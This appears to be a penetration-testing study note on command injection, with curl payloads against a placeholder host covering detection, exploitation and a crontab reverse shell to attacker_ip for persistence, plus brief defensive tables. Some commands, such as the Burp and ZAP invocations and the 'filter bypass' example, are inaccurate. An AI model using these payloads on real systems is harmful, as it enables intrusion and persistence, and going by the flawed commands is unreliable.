```markdown
---
tags:
  - cpts
  - penetration-testing
  - "Command Injection Attacks"
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# Command Injection Attacks

> **🎯 Objective:** Master the detection, exploitation, and prevention of command injection vulnerabilities in web applications.

---

## 📋 Overview

**Command Injection** occurs when an attacker can execute arbitrary operating system commands on a server that is running an application. This vulnerability typically results from insufficient input validation and can lead to complete system compromise.

This module covers the complete spectrum of command injection attacks, including basic detection techniques, advanced exploitation methods, and defensive measures.

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
curl -s http://target.com/vulnerable-endpoint?param=;whoami
```

### Service-Specific Enumeration
```bash
burp-suite --scan http://target.com/vulnerable-endpoint
owasp-zap --start-scan http://target.com/vulnerable-endpoint
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Basic command injection | Full system access | High |
| Blind command injection | Remote code execution | Critical |
| Filter bypass methods | Bypassing security controls | Medium |

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Basic Command Injection
```bash
curl -s http://target.com/vulnerable-endpoint?param=;id
```

### Attack Vector 2: Blind Command Injection
```bash
curl -s http://target.com/vulnerable-endpoint?param=$(sleep 5)
```

### Attack Vector 3: Filter Bypass Methods
```bash
curl -s http://target.com/vulnerable-endpoint?param=;$(echo "whoami" > /tmp/flag.txt)
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
curl -s http://target.com/vulnerable-endpoint?param=;sudo whoami
```

### Persistence & Lateral Movement
```bash
curl -s http://target.com/vulnerable-endpoint?param=;echo '*/1 * * * * /bin/bash -i >& /dev/tcp/attacker_ip/4444 0>&1' | crontab -
```

---

## 🗺️ Exam Mental Model

```text
Command Injection -> Detection -> Exploitation -> Post-Exploitation -> Defense
```

> [!SUCCESS] Command Injection Rule of Thumb
> Always validate and sanitize user inputs to prevent command injection.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Basic command injection | Use WAF rules | Input validation and sanitization |
| Blind command injection | Time-based detection | Secure coding practices |
| Filter bypass methods | Systematic testing | Regular security audits |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Command injection vulnerabilities occur due to insufficient input validation.
> 2. Use tools like Burp Suite and OWASP ZAP for detection and exploitation.
> 3. Implement secure coding practices and regular security audits.

---

## 🔗 Related Topics

- [[Web Application Security]]
- [[Secure Coding Practices]]
- [[Penetration Testing Techniques]]

---

## 🧪 Practice

- [ ] HTB Room: Command Injection
- [ ] CTF Challenge: Web Exploitation
- [ ] Reproduce exploit manually without tools
```